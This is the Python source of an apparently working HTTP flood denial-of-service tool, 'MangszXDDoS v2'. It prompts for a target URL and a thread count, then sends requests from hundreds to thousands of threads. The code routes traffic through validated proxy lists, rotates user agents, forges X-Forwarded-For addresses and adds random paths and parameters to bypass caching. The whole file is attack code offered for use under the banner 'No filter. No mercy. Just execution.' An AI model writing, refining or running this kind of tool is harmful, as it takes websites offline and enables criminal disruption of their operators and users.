import requests
import threading
import random
import time
import sys
import os
from concurrent.futures import ThreadPoolExecutor, as_completed
from queue import Queue
import urllib3

urllib3.disable_warnings()

# ============ MangszXDDoS v2 - Stable RPS Edition ============

class ProxyManager:
    def __init__(self, proxy_file="proxy.txt"):
        self.proxies = []
        self.alive_proxies = []
        self.lock = threading.Lock()
        self.load_proxies(proxy_file)
        
    def load_proxies(self, proxy_file):
        try:
            with open(proxy_file, 'r') as f:
                self.proxies = [p.strip() for p in f if p.strip()]
            print(f"[+] Loaded {len(self.proxies)} proxies")
        except:
            print("[!] proxy.txt not found, creating sample")
            with open(proxy_file, 'w') as f:
                f.write("http://127.0.0.1:8080\nhttp://127.0.0.1:8081")
            self.proxies = []
            
    def validate_proxy(self, proxy, test_url="https://httpbin.org/ip"):
        try:
            r = requests.get(test_url, proxies={"http": proxy, "https": proxy}, timeout=5)
            if r.status_code == 200:
                return True
        except:
            pass
        return False
        
    def get_random_proxy(self):
        with self.lock:
            if self.alive_proxies:
                return random.choice(self.alive_proxies)
            elif self.proxies:
                return random.choice(self.proxies)
            return None
            
    def validate_all(self):
        print("[*] Validating proxies (this may take a moment)...")
        valid = []
        for p in self.proxies[:100]:  # limit to 100 for speed
            if self.validate_proxy(p):
                valid.append(p)
        with self.lock:
            self.alive_proxies = valid
        print(f"[+] {len(valid)} working proxies ready")


class MangszXDDoS_V2:
    def __init__(self):
        self.name = "MangszXDDoS"
        self.version = "ZCore-Stable"
        self.running = True
        self.request_count = 0
        self.success_count = 0
        self.fail_count = 0
        self.lock = threading.Lock()
        
        # Session pool untuk keep-alive
        self.session_pool = Queue()
        
    def load_useragents(self, filepath="ua.txt"):
        try:
            with open(filepath, 'r') as f:
                uas = [line.strip() for line in f if line.strip()]
            print(f"[+] Loaded {len(uas)} useragents")
            return uas
        except:
            default = [
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0",
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
                "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
                "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X)",
                "Mozilla/5.0 (Linux; Android 13; SM-S901B)",
            ]
            return default
            
    def create_session(self):
        session = requests.Session()
        session.verify = False
        session.headers.update({
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.9',
            'Accept-Encoding': 'gzip, deflate, br',
            'Connection': 'keep-alive',
            'Sec-Fetch-Dest': 'document',
            'Sec-Fetch-Mode': 'navigate',
            'Sec-Fetch-Site': 'none',
            'Sec-Fetch-User': '?1',
            'Cache-Control': 'max-age=0',
        })
        return session
        
    def attack_request(self, url, proxy, useragent, session):
        """Single request dengan persistent connection"""
        # Random path dan param buat bypass cache
        random_path = f"/{random.randint(1000,999999)}"
        random_params = f"?_={int(time.time()*1000)}&r={random.randint(1,999999)}"
        
        full_url = url.rstrip('/') + random_path + random_params
        
        headers = {
            'User-Agent': useragent,
            'Referer': url,
            'X-Forwarded-For': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}",
        }
        
        proxies_dict = {"http": proxy, "https": proxy} if proxy else None
        
        try:
            response = session.get(full_url, headers=headers, proxies=proxies_dict, timeout=3)
            return response.status_code == 200 or response.status_code == 403
        except:
            return False
            
    def worker(self, target_url, proxies, useragents, thread_id):
        session = self.create_session()
        proxy_manager = proxies
        ua_len = len(useragents)
        counter = 0
        
        while self.running:
            proxy = proxy_manager.get_random_proxy()
            ua = useragents[counter % ua_len]
            
            result = self.attack_request(target_url, proxy, ua, session)
            
            with self.lock:
                self.request_count += 1
                if result:
                    self.success_count += 1
                else:
                    self.fail_count += 1
                    
            counter += 1
            
    def start(self, target_url, threads=500):
        print(f"""
╔══════════════════════════════════════════════╗
║     MangszXDDoS v2 - STABLE RPS EDITION      ║
║     Target: {target_url[:50]}                      
║     Threads: {threads}                              
╚══════════════════════════════════════════════╝
        """)
        
        # Load components
        proxy_manager = ProxyManager()
        useragents = self.load_useragents()
        
        # Validate proxies dulu biar gak banyak yang mati
        proxy_manager.validate_all()
        
        print(f"[+] Starting attack with {threads} stable threads...")
        print("[+] Press Ctrl+C to stop\n")
        
        # Start workers
        workers = []
        for i in range(threads):
            t = threading.Thread(target=self.worker, args=(target_url, proxy_manager, useragents, i))
            t.daemon = True
            t.start()
            workers.append(t)
            
        # Real-time stats display
        start_time = time.time()
        last_count = 0
        last_time = start_time
        
        try:
            while self.running:
                time.sleep(1)
                current_time = time.time()
                current_count = self.request_count
                current_success = self.success_count
                
                elapsed = current_time - start_time
                rps = (current_count - last_count) / (current_time - last_time) if (current_time - last_time) > 0 else 0
                success_rate = (current_success / current_count * 100) if current_count > 0 else 0
                
                os.system('clear' if os.name == 'posix' else 'cls')
                print(f"""
┌─────────────────────────────────────────────────┐
│ M a n g s z X D D o S   -   S T A B L E        │
├─────────────────────────────────────────────────┤
│ Total Requests:  {current_count:>12,}                   
│ Success:         {current_success:>12,}                   
│ Failed:          {(current_count - current_success):>12,}                   
│ Success Rate:    {success_rate:>11.2f}%                   
│ Current RPS:     {rps:>12.0f} req/sec                   
│ Avg RPS:         {(current_count/elapsed):>12.0f} req/sec                   
│ Active Threads:  {threads:>12}                   
│ Elapsed:         {elapsed:>12.0f}s                   
└─────────────────────────────────────────────────┘
                """)
                
                last_count = current_count
                last_time = current_time
                
        except KeyboardInterrupt:
            self.running = False
            print("\n[!] Stopping attack...")
            time.sleep(2)
            
            total_time = time.time() - start_time
            print(f"""
╔══════════════════════════════════════════════╗
║ FINAL STATS                                  ║
╠══════════════════════════════════════════════╣
║ Total Time:    {total_time:.1f}s                         
║ Total Req:     {self.request_count:,}                         
║ Avg RPS:       {(self.request_count/total_time):.0f} req/sec                
║ Success Rate:  {(self.success_count/self.request_count*100):.1f}%                         
╚══════════════════════════════════════════════╝
            """)


if __name__ == "__main__":
    # Banner
    print("""
    ███╗   ███╗ █████╗ ███╗   ██╗ ██████╗ ███████╗███████╗
    ████╗ ████║██╔══██╗████╗  ██║██╔════╝ ██╔════╝╚══███╔╝
    ██╔████╔██║███████║██╔██╗ ██║██║  ███╗███████╗  ███╔╝ 
    ██║╚██╔╝██║██╔══██║██║╚██╗██║██║   ██║╚════██║ ███╔╝  
    ██║ ╚═╝ ██║██║  ██║██║ ╚████║╚██████╔╝███████║███████╗
    ╚═╝     ╚═╝╚═╝  ╚═╝╚═╝  ╚═══╝ ╚═════╝ ╚══════╝╚══════╝
    
              XDDoS v2 - STABLE RPS EDITION
              No filter. No mercy. Just execution.
    """)
    
    target = input("[?] Target URL (with http:// or https://): ")
    threads = int(input("[?] Threads (500-2000 for stable RPS): "))
    
    if not target.startswith("http"):
        target = "https://" + target
        
    attacker = MangszXDDoS_V2()
    attacker.start(target, threads)